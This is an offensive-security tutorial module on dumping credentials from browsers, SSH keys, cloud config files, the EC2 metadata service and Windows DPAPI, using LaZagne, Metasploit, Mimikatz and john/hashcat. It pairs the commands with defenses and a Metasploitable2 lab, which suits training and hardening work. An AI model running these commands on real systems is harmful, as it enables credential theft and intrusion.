# Option A — Advanced Credential Dumping

Beyond basic hash extraction — this covers credential dumping from browsers, password managers, cloud credentials, SSH agents, and application-specific stores.

---

## OSI Layer Context

All credential dumping happens at **Layer 7 (Application)** — extracting data from application storage, memory, and configuration files.

---

## Tools

### LaZagne — All-in-One Credential Extractor

```bash
# Download (run on target — Windows or Linux)
# Windows: LaZagne.exe
# Linux: python3 laZagne.py

# Run all modules
python3 laZagne.py all

# Specific modules
python3 laZagne.py browsers          # Chrome, Firefox, Opera, etc.
python3 laZagne.py sysadmin          # SSH keys, Filezilla, WinSCP
python3 laZagne.py databases         # MySQL, PostgreSQL, Oracle creds
python3 laZagne.py mails             # Thunderbird, Outlook
python3 laZagne.py wifi              # Saved Wi-Fi passwords
python3 laZagne.py memory            # memory dump parsing
python3 laZagne.py git               # Git credential store

# Save output
python3 laZagne.py all -oN           # normal text
python3 laZagne.py all -oJ           # JSON format
python3 laZagne.py all -vv           # verbose

# Run via Meterpreter
meterpreter> upload /tmp/laZagne.py /tmp/
meterpreter> execute -f python3 -a '/tmp/laZagne.py all -oJ' -H -i
```

**Weakness exposed:** Cleartext credentials stored in browser profiles, SSH config, app config files  
**Defense:** Password manager with master password; don't save passwords in browsers on shared systems

---

### Browser Credential Extraction

```bash
# Chrome/Chromium (Linux) — SQLite database
sqlite3 ~/.config/google-chrome/Default/Login\ Data \
  "SELECT origin_url, username_value, password_value FROM logins;"
# Note: passwords are encrypted with DPAPI (Windows) or keyring (Linux)

# Firefox
# SQLite database:
sqlite3 ~/.mozilla/firefox/*.default-release/logins.json
# Decrypt with firepwd.py:
python3 /opt/firepwd/firepwd.py ~/.mozilla/firefox/*.default-release/

# Windows — Chrome decryption (DPAPI)
# Via Metasploit post module:
msfconsole
use post/multi/gather/chrome_passwords
set SESSION 1
run

# Dump all browser data with LaZagne
python3 laZagne.py browsers -v
```

**Weakness exposed:** Cleartext credentials stored in browser profile after decryption  
**Defense:** Use a dedicated password manager; don't save passwords in browsers

---

### SSH Key Harvesting

```bash
# Find all private keys on a Linux system
find / -name "id_rsa" -o -name "id_dsa" -o -name "id_ecdsa" -o -name "*.pem" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null
find / -name "known_hosts" 2>/dev/null

# Check for unprotected private keys
find / -name "id_rsa" 2>/dev/null -exec ls -la {} \;
# If permissions are 644 or 666 → usable immediately

# Common locations
cat ~/.ssh/id_rsa
cat ~/.ssh/config               # lists all host/key mappings
cat /home/*/.ssh/id_rsa
cat /root/.ssh/id_rsa
cat /etc/ssh/ssh_host_rsa_key   # server host key (if readable)

# Windows SSH keys
# C:\Users\user\.ssh\id_rsa
# C:\ProgramData\ssh\

# Crack passphrase-protected key
ssh2john id_rsa > id_rsa_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa_hash.txt
hashcat -m 22931 id_rsa_hash.txt /usr/share/wordlists/rockyou.txt

# Use key directly
chmod 600 id_rsa
ssh -i id_rsa user@192.168.1.10
```

**Weakness exposed:** Private keys without passphrases; world-readable key files  
**Defense:** Always protect private keys with strong passphrases; file permission 600; audit with find

---

### Cloud Credential Extraction

```bash
# AWS credentials
cat ~/.aws/credentials
cat ~/.aws/config
# Environment variables:
env | grep -i aws
# Instance metadata (from compromised EC2):
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/

# GCP credentials
cat ~/.config/gcloud/credentials.db
cat ~/.config/gcloud/application_default_credentials.json
find / -name "*.json" 2>/dev/null | xargs grep -l "client_secret" 2>/dev/null

# Azure credentials
cat ~/.azure/accessTokens.json
cat ~/.azure/azureProfile.json
find / -name "*.publishsettings" 2>/dev/null

# Docker registry credentials
cat ~/.docker/config.json

# Kubernetes credentials
cat ~/.kube/config    # contains cluster certificates and tokens

# Terraform state files (may contain credentials)
find / -name "*.tfstate" 2>/dev/null | xargs grep -l "password\|secret\|key" 2>/dev/null

# Check for .env files with secrets
find / -name ".env" -o -name "*.env" 2>/dev/null | xargs grep -l "PASSWORD\|SECRET\|API_KEY" 2>/dev/null
```

**Weakness exposed:** Cloud credentials with admin access; exposed instance metadata endpoint  
**Defense:** Use IAM roles instead of static keys; block IMDS v1 (require IMDSv2); secrets manager

---

### Windows Credential Manager / DPAPI

```bash
# From compromised Windows (Meterpreter → kiwi):
meterpreter> load kiwi
meterpreter> creds_all

# dpapi module (Mimikatz)
# Enumerate stored credentials:
# cmdkey /list

# From cmd on target:
# vaultcmd /listcreds:"Windows Credentials"

# Decrypt with Mimikatz:
dpapi::cred /in:C:\Users\user\AppData\Local\Microsoft\Credentials\CRED_FILE
dpapi::masterkey /in:C:\Users\user\AppData\Roaming\Microsoft\Protect\SID\MASTERKEY_FILE /password:user_password

# WiFi passwords (Windows)
# netsh wlan show profile name="SSID" key=clear
# Or via LaZagne:
python3 laZagne.py wifi
```

**Weakness exposed:** All Windows-stored credentials (web, VPN, network shares, WiFi)  
**Defense:** Credential Guard; don't save domain credentials in Credential Manager

---

## Hands-On Lab Scenario

```bash
# Target: Metasploitable2 / compromised Linux host

# Step 1 — Find all SSH keys
find /home -name "*.rsa" -o -name "id_*" 2>/dev/null
find /root -name "id_*" 2>/dev/null

# Step 2 — Find config files with passwords
grep -r "password" /etc/*.conf 2>/dev/null
grep -r "password" /var/www/html/ 2>/dev/null
# DVWA config:
cat /var/www/html/dvwa/config/config.inc.php | grep -i pass

# Step 3 — Dump browser creds (after gaining GUI access)
python3 laZagne.py browsers -v

# Step 4 — Check for cloud credentials
find / -name ".aws" -o -name ".gcloud" -o -name ".azure" 2>/dev/null
env | grep -iE "aws|azure|gcp|secret|api_key|token"

# Step 5 — Document all discovered credentials
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| Passwords saved in browsers | Instant extraction with LaZagne | Password manager; don't use browser storage |
| SSH private keys without passphrases | Immediate lateral movement | Always protect with passphrase |
| Hardcoded credentials in config files | Full service compromise | Secrets manager (Vault, AWS Secrets Manager) |
| AWS static keys on filesystem | Full cloud account compromise | IAM roles; rotate keys; use IMDSv2 |
| .env files with secrets committed | Credential exposure | .gitignore .env files; git-secrets pre-commit hook |
| DPAPI without Credential Guard | All stored Windows creds extractable | Enable Credential Guard |
